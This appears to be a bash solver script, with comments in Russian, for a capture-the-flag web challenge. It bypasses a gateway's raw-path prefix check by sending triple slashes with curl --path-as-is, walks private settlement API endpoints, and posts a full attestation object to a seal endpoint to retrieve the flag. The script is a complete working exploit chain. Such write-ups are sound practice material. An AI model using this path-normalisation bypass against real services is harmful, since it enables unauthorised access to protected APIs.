#!/bin/bash
set -u
# «Теневой транзит» (Web, Средний) — http://89.108.127.99:14748
# Цепочка: service-desc -> /ops/dispatch (обход охраны ///) -> cycles/current ->
# attestations/<reference> -> cycles/seal с полным объектом аттестации в теле.
B=${1:-http://89.108.127.99:14748}

echo "══════════ 1. профиль интеграции (кто эти два компонента) ══════════"
curl -sS -m 15 "$B/api/v1/integration/profile"; echo
echo "  в заголовках /api/v1/overview спрятан путь монитора:"
curl -sS -m 15 -D - -o /dev/null "$B/api/v1/overview" | grep -i '^link:'
sleep 0.4

echo
echo "══════════ 2. охрана гейтвея: startswith(\"/ops/\") по сырому пути ══════════"
printf '  /ops/dispatch        -> '; curl -sS -m 15 -o /tmp/a -w '%{http_code} ' "$B/ops/dispatch"; head -c 90 /tmp/a; echo
printf '  ///ops/dispatch      -> '; curl -sS -m 15 --path-as-is -o /tmp/b -w '%{http_code} ' "$B///ops/dispatch"; head -c 300 /tmp/b; echo
sleep 0.4

echo
echo "══════════ 3. карта приватного v2 из dispatch ══════════"
DISP=$(curl -sS -m 15 --path-as-is "$B///ops/dispatch")
CUR=$(echo "$DISP" | sed -n 's/.*"current_cycle":"\([^"]*\)".*/\1/p')
ATT=$(echo "$DISP" | sed -n 's/.*"attestation":"\([^"]*\)".*/\1/p')
SEAL=$(echo "$DISP" | sed -n 's/.*"seal":"\([^"]*\)".*/\1/p')
echo "  current_cycle = $CUR"; echo "  attestation   = $ATT"; echo "  seal          = $SEAL"

echo
echo "══════════ 4. текущий цикл ══════════"
# охрана смотрит startswith("/settlement/") по сырому пути, поэтому три слэша
CURJ=$(curl -sS -m 15 --path-as-is "$B///${CUR#/}")
echo "  $CURJ"
REF=$(echo "$CURJ" | sed -n 's/.*"reference":"\([^"]*\)".*/\1/p')
echo "  reference = $REF"; sleep 0.4

echo
echo "══════════ 5. аттестация по эталону ══════════"
ATTJ=$(curl -sS -m 15 --path-as-is "$B///settlement/private/v2/attestations/$REF")
echo "  $ATTJ"; sleep 0.4

echo
echo "══════════ 6. печать цикла: аттестация ПОЛНЫМ объектом в теле ══════════"
printf '  без контекста          -> '
curl -sS -m 15 --path-as-is -X POST "$B///settlement/private/v2/cycles/seal" \
  -H 'Content-Type: application/json' -d "{\"reference\":\"$REF\"}"; echo
printf '  полным объектом        -> '
SEALJ=$(curl -sS -m 15 --path-as-is -X POST "$B///settlement/private/v2/cycles/seal" \
  -H 'Content-Type: application/json' -d "$ATTJ")
echo "$SEALJ"

echo
echo "══════════ 7. флаг ══════════"
echo "$SEALJ" | grep -aoE 'CTF365\{[^}]{1,200}\}'
